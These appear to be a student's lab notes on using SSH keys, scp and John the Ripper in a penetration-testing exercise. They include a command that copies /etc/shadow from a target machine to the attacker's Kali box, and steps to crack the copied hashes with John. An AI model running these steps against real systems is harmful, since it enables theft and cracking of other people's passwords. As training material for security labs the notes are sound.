## SCP
Secure Copy is used when you want to transfer files between machines in a secure fashion without the use of a password via an ssh connection. It uses a ssh key to connect to the remote system.  
  
---

From your kali machine, run:  
```
ssh-keygen  
```
to create a public/private rsa key pair.   

---

To deploy the public key to the target machine, use  
```
ssh-copy-id [user]@[ip]  
```

---

Once this is done, you can copy local files or remote files:    
Local files to remote system:  
```
scp [local file you wish to copy] [user of local host]@[ip of remote host]:[filepath of directory you wish to copy to]  
```
Example from lab:  
```
scp /etc/shadow student@192.168.73.130:/home/student  
```
*Note: In order to copy the shadow file from target 3 to my kali box, I needed to open port 22 on my kali machine and send the file from target 3 to kali, not vice versa as the root account on target 3 doesn't have a password. To open port 22 on kali linux, run ```sudo systemctl start ssh.socket``` followed by ```sudo systemctl enable ssh.socket```, and ```sudo systemctl status ssh.socket``` to make sure that it's running properly.  

---

## John the Ripper:  
Once the /etc/shadow file and /etc/passwd files are on the kali machine, run john against each of the files:
```
sudo john shadow
```
For help using john:
```
sudo john -help
```